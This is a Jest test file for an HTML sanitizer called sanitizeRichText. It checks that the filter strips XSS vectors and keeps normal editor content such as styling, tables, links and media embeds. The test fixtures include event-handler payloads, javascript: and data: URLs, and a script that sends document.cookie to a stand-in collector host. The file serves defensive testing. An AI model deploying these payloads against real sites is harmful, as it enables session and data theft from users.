import { sanitizeRichText } from './richText'

/** 過濾後丟進真正的 DOM，檢查瀏覽器實際會看到什麼 */
const render = (html: string) => {
  const container = document.createElement('div')
  container.innerHTML = sanitizeRichText(html)
  return container
}
const eventAttributes = (container: HTMLElement) =>
  Array.from(container.querySelectorAll('*')).flatMap(element =>
    Array.from(element.attributes)
      .map(attribute => attribute.name)
      .filter(name => /^on/i.test(name)),
  )

describe('sanitizeRichText：擋下可以執行程式的內容', () => {
  test.each([
    ['圖片載入失敗事件', '<img src="x" onerror="alert(1)">'],
    ['大小寫混寫的事件屬性', '<img src=x oNeRrOr=alert(1)>'],
    ['不加引號、用斜線分隔的事件屬性', '<img/src=x/onerror=alert(1)>'],
    ['details 的 ontoggle', '<details open ontoggle="alert(1)"><summary>x</summary></details>'],
    ['段落上的滑鼠事件', '<p onmouseover="alert(1)" onclick="alert(2)">text</p>'],
    ['可聚焦元素的 onfocus', '<a href="#" onfocus="alert(1)" autofocus>x</a>'],
    ['影片的 onloadstart', '<video src="https://cdn.example.test/a.mp4" onloadstart="alert(1)"></video>'],
    ['svg 的 onload', '<svg onload="alert(1)"><circle r="1"></circle></svg>'],
    ['svg 動畫事件', '<svg><animate onbegin="alert(1)" attributeName="x"></animate></svg>'],
    ['body 標籤的 onload', '<body onload="alert(1)">x</body>'],
    ['表單的 formaction', '<form><button formaction="javascript:alert(1)">go</button></form>'],
  ])('%s', (_label, payload) => {
    const container = render(payload)

    expect(eventAttributes(container)).toEqual([])
    expect(container.querySelector('script, svg, form, button, body, animate')).toBeNull()
    expect(container.innerHTML).not.toMatch(/alert\(/)
  })

  test('script 連內容一起拿掉，前後的文字留著', () => {
    const container = render(
      '<p>before</p><script>fetch("https://collector.example.test/?c=" + document.cookie)</script><p>after</p>',
    )

    expect(container.querySelector('script')).toBeNull()
    expect(container.textContent).toBe('beforeafter')
  })

  test.each([
    ['style 標籤', '<style>body { display: none }</style><p>x</p>'],
    ['noscript', '<noscript><img src=x onerror=alert(1)></noscript><p>x</p>'],
    ['template', '<template><script>alert(1)</script></template><p>x</p>'],
    ['textarea 裡藏標籤', '<textarea></textarea><img src=x onerror=alert(1)><p>x</p>'],
  ])('%s 不會留下來', (_label, payload) => {
    const container = render(payload)

    expect(container.querySelector('style, noscript, template, textarea, script')).toBeNull()
    expect(eventAttributes(container)).toEqual([])
    expect(container.textContent).toContain('x')
  })

  test.each([
    ['javascript: 連結', '<a href="javascript:alert(1)">x</a>'],
    ['大小寫與空白混寫的 javascript:', '<a href="  JaVaScRiPt:alert(1)">x</a>'],
    ['用字元參照拆開的 javascript:', '<a href="jav&#x09;ascript:alert(1)">x</a>'],
    ['用換行拆開的 javascript:', '<a href="java\nscript:alert(1)">x</a>'],
    ['vbscript:', '<a href="vbscript:msgbox(1)">x</a>'],
    ['data:text/html 連結', '<a href="data:text/html,<script>alert(1)</script>">x</a>'],
  ])('%s 的 href 被清掉，文字留著', (_label, payload) => {
    const link = render(payload).querySelector('a')

    expect(link).not.toBeNull()
    expect(link?.getAttribute('href') || '').toBe('')
    expect(link?.textContent).toBe('x')
  })

  test.each([
    ['javascript: 來源', '<iframe src="javascript:alert(1)"></iframe>'],
    ['data: 來源', '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>'],
    ['http 來源', '<iframe src="http://video.example.test/embed/1"></iframe>'],
    ['站內相對路徑', '<iframe src="/admin"></iframe>'],
    ['只有斜線、沒有主機的網址', '<iframe src="///admin"></iframe>'],
    ['反斜線混寫的網址', '<iframe src="/\\evil.example.test/x"></iframe>'],
  ])('嵌入框的%s不放行', (_label, payload) => {
    const frame = render(payload).querySelector('iframe')

    expect(frame?.getAttribute('src') || '').toBe('')
  })

  test('嵌入框的 srcdoc 與事件屬性被拿掉', () => {
    const frame = render(
      '<iframe src="https://video.example.test/embed/1" srcdoc="<script>alert(1)</script>" onload="alert(1)"></iframe>',
    ).querySelector('iframe')

    expect(frame?.getAttribute('src')).toBe('https://video.example.test/embed/1')
    expect(frame?.hasAttribute('srcdoc')).toBe(false)
    expect(frame?.hasAttribute('onload')).toBe(false)
  })

  test.each([
    ['object', '<object data="https://files.example.test/x.swf"></object>'],
    ['embed', '<embed src="https://files.example.test/x.swf">'],
    ['base', '<base href="https://evil.example.test/">'],
    ['meta 轉址', '<meta http-equiv="refresh" content="0;url=https://evil.example.test/">'],
    ['link 樣式表', '<link rel="stylesheet" href="https://evil.example.test/x.css">'],
    ['math', '<math><mtext><img src=x onerror=alert(1)></mtext></math>'],
    ['input', '<input autofocus onfocus="alert(1)">'],
  ])('%s 標籤被拿掉', (_label, payload) => {
    const container = render(payload)

    expect(container.querySelector('object, embed, base, meta, link, math, input')).toBeNull()
    expect(eventAttributes(container)).toEqual([])
  })

  test('樣式裡可以蓋住版面的屬性被拿掉，一般排版樣式留著', () => {
    const block = render(
      '<div style="position:fixed;top:0;left:0;z-index:9999;opacity:0;width:100%;color:#ff0000;text-align:center">x</div>',
    ).querySelector('div')
    const style = block?.getAttribute('style') || ''

    expect(style).not.toMatch(/position|z-index|opacity|top|left/)
    expect(style).toMatch(/color:\s*#ff0000/)
    expect(style).toMatch(/text-align:\s*center/)
  })

  test.each([
    ['expression()', '<p style="width: expression(alert(1))">x</p>'],
    ['url(javascript:)', '<p style="background-image: url(javascript:alert(1))">x</p>'],
  ])('樣式裡的 %s 被拿掉', (_label, payload) => {
    const style = render(payload).querySelector('p')?.getAttribute('style') || ''

    expect(style).not.toMatch(/expression|javascript/i)
  })

  test('註解被拿掉', () => {
    expect(sanitizeRichText('<p>a</p><!-- <script>alert(1)</script> --><p>b</p>')).not.toMatch(/<!--|script/)
  })

  test.each([[undefined], [null], [123], [{ blocks: [] }], [['<p>x</p>']]])('不是字串（%p）回空字串', value => {
    expect(sanitizeRichText(value)).toBe('')
  })
})

describe('sanitizeRichText：正常的編輯器內容原樣保留', () => {
  test('段落、標題、粗斜體、底線、刪除線、上下標、引言、程式碼', () => {
    const html =
      '<h2 style="text-align:center;">標題</h2><p style="text-indent:2em;"><strong>粗</strong><em>斜</em><u>底線</u><s>刪</s><sup>上</sup><sub>下</sub></p>' +
      '<blockquote>引言</blockquote><pre><code>const a = 1 &lt; 2</code></pre><hr/>'
    const container = render(html)

    expect(container.querySelectorAll('h2, p, strong, em, u, s, sup, sub, blockquote, pre, code, hr')).toHaveLength(12)
    expect(container.querySelector('h2')?.getAttribute('style')).toMatch(/text-align:\s*center/)
    expect(container.querySelector('p')?.getAttribute('style')).toMatch(/text-indent:\s*2em/)
    expect(container.querySelector('code')?.textContent).toBe('const a = 1 < 2')
  })

  test('顏色、底色、字級、字型、行高、字距', () => {
    const span = render(
      '<span style="color:#f39c12;background-color:#ffffff;font-size:24px;font-family:Arial;line-height:1.75;letter-spacing:2px">字</span>',
    ).querySelector('span')
    const style = span?.getAttribute('style') || ''

    ;[
      'color:#f39c12',
      'background-color:#ffffff',
      'font-size:24px',
      'font-family:Arial',
      'line-height:1.75',
      'letter-spacing:2px',
    ].forEach(rule => expect(style.replace(/\s+/g, '')).toContain(rule))
  })

  test('清單與連結', () => {
    const container = render(
      '<ul><li>一</li><li>二</li></ul><ol start="3"><li>三</li></ol><p><a href="https://example.test/a?b=1&amp;c=2" target="_blank" rel="noopener">連結</a> <a href="mailto:hi@example.test">信箱</a> <a href="/programs/1">站內</a></p>',
    )
    const links = Array.from(container.querySelectorAll('a')).map(link => link.getAttribute('href'))

    expect(container.querySelectorAll('li')).toHaveLength(3)
    expect(container.querySelector('ol')?.getAttribute('start')).toBe('3')
    expect(links).toEqual(['https://example.test/a?b=1&c=2', 'mailto:hi@example.test', '/programs/1'])
    expect(container.querySelector('a')?.getAttribute('target')).toBe('_blank')
  })

  test('Braft 的圖片區塊（對齊、浮動、尺寸）', () => {
    const container = render(
      '<div class="media-wrap image-wrap align-center" style="text-align:center"><img class="media-wrap image-wrap align-center" alt="說明" src="https://static.example.test/images/demo/a.png" width="600px" height="auto" style="width:600px;height:auto;float:left"/></div>',
    )
    const image = container.querySelector('img')

    expect(container.querySelector('div')?.className).toBe('media-wrap image-wrap align-center')
    expect(image?.getAttribute('src')).toBe('https://static.example.test/images/demo/a.png')
    expect(image?.getAttribute('alt')).toBe('說明')
    expect(image?.getAttribute('width')).toBe('600px')
    expect((image?.getAttribute('style') || '').replace(/\s+/g, '')).toContain('float:left')
  })

  test('貼上的 base64 圖片', () => {
    const source =
      'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=='

    expect(render(`<img src="${source}">`).querySelector('img')?.getAttribute('src')).toBe(source)
  })

  test('Braft 的嵌入區塊（https 影片）與影音', () => {
    const container = render(
      '<div class="media-wrap embed-wrap"><div class="embed-wrap"><iframe width="560" height="315" src="https://www.youtube.com/embed/abc123" frameborder="0" allow="accelerometer; autoplay; encrypted-media" allowfullscreen></iframe></div></div>' +
        '<div class="media-wrap video-wrap"><video controls class="media-wrap video-wrap" src="https://static.example.test/v.mp4" poster="https://static.example.test/p.jpg"></video></div>' +
        '<div class="media-wrap audio-wrap"><audio controls src="https://static.example.test/a.mp3"></audio></div>',
    )
    const frame = container.querySelector('iframe')

    expect(frame?.getAttribute('src')).toBe('https://www.youtube.com/embed/abc123')
    expect(frame?.getAttribute('width')).toBe('560')
    expect(frame?.hasAttribute('allowfullscreen')).toBe(true)
    expect(frame?.getAttribute('allow')).toContain('autoplay')
    expect(container.querySelector('video')?.getAttribute('src')).toBe('https://static.example.test/v.mp4')
    expect(container.querySelector('video')?.hasAttribute('controls')).toBe(true)
    expect(container.querySelector('audio')?.getAttribute('src')).toBe('https://static.example.test/a.mp3')
  })

  test('舊式嵌入碼的協定相對網址留著', () => {
    const frame = render(
      '<iframe src="//www.youtube.com/embed/abc123" width="560" height="315"></iframe>',
    ).querySelector('iframe')

    expect(frame?.getAttribute('src')).toBe('//www.youtube.com/embed/abc123')
  })

  test('線上內容實際用到的標籤都留著（2026-12 抽樣 15 個富文字欄位）', () => {
    const tags = [
      'p',
      'li',
      'strong',
      'h1',
      'h2',
      'h3',
      'h4',
      'code',
      'a',
      'kbd',
      'div',
      'ul',
      'ol',
      'span',
      'blockquote',
      'pre',
      'figure',
      'figcaption',
      'em',
      'i',
      'u',
      'b',
      'section',
      'ins',
      'small',
    ]
    const container = render(
      tags.map(tag => `<${tag}>x</${tag}>`).join('') +
        '<br/><hr/><table><colgroup><col/></colgroup><thead><tr><th>x</th></tr></thead><tbody><tr><td>x</td></tr></tbody></table>',
    )

    tags.forEach(tag => expect(container.querySelector(tag)).not.toBeNull())
    ;['br', 'hr', 'table', 'colgroup', 'col', 'thead', 'tbody', 'tr', 'th', 'td'].forEach(tag =>
      expect(container.querySelector(tag)).not.toBeNull(),
    )
  })

  test('線上內容實際用到的樣式屬性都留著', () => {
    const rules = [
      'color:#333333',
      'margin-bottom:8px',
      'margin-top:8px',
      'font-weight:700',
      'padding-left:16px',
      'font-size:18px',
      'font-family:Arial',
      'line-height:1.6',
      'margin:0px',
      'list-style-type:disc',
      'margin-left:24px',
      'text-align:justify',
      'border-left:4px solid #cccccc',
      'display:block',
      'width:80%',
      'border-radius:4px',
      'text-decoration:underline',
      'text-justify:inter-ideograph',
    ]
    const style = (
      render(`<p style="${rules.join(';')}">x</p>`)
        .querySelector('p')
        ?.getAttribute('style') || ''
    ).replace(/\s+/g, '')

    rules.forEach(rule => expect(style).toContain(rule.replace(/\s+/g, '')))
  })

  test('表格', () => {
    const container = render(
      '<table class="bf-table" style="width:100%;border-collapse:collapse"><tbody><tr><td colspan="2" rowspan="1" style="text-align:center;vertical-align:middle">合併</td></tr><tr><th scope="col">甲</th><td>乙</td></tr></tbody></table>',
    )
    const cell = container.querySelector('td')

    expect(container.querySelector('table')?.className).toBe('bf-table')
    expect(cell?.getAttribute('colspan')).toBe('2')
    expect((cell?.getAttribute('style') || '').replace(/\s+/g, '')).toContain('vertical-align:middle')
    expect(container.querySelectorAll('tr')).toHaveLength(2)
  })

  test('data-* 屬性留著', () => {
    const span = render('<span data-foo="bar" data-id="12" class="braft-emoticon-wrap">字</span>').querySelector('span')

    expect(span?.getAttribute('data-foo')).toBe('bar')
    expect(span?.getAttribute('data-id')).toBe('12')
    expect(span?.className).toBe('braft-emoticon-wrap')
  })

  test('純文字、中文、表情符號與特殊字元不變', () => {
    const text = '學習筆記：1 < 2 且 3 > 2，價格 NT$1,000（含稅）🐶 & "引號"'
    const container = render(`<p>${text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')}</p>`)

    expect(container.querySelector('p')?.textContent).toBe(text)
  })

  test('過濾結果再過濾一次不會變（重複顯示不會越濾越少）', () => {
    const html =
      '<div class="media-wrap image-wrap" style="text-align:center"><img src="https://static.example.test/a.png" style="width:300px"/></div><p style="text-align:right;"><span style="color:#07a9fe">字</span></p>'
    const once = sanitizeRichText(html)

    expect(sanitizeRichText(once)).toBe(once)
  })
})
